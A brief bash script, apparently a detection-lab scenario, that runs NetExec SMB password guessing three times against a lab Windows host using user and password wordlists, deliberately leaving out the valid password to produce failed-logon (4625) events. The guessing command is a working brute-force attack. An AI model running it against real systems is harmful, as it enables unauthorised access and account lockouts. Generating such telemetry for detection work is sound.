#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"
source ../lab.env 2>/dev/null || { echo "copy scenarios/lab.env.example to scenarios/lab.env"; exit 1; }
echo "[S2] SMB password guessing without a valid password (4625 x N)"
grep -v 'Winter2026!' ../wordlists/passwords.txt > /tmp/s2_passwords.txt
for i in 1 2 3; do nxc smb "$VICTIM_WIN" -u ../wordlists/users.txt -p /tmp/s2_passwords.txt --continue-on-success; done
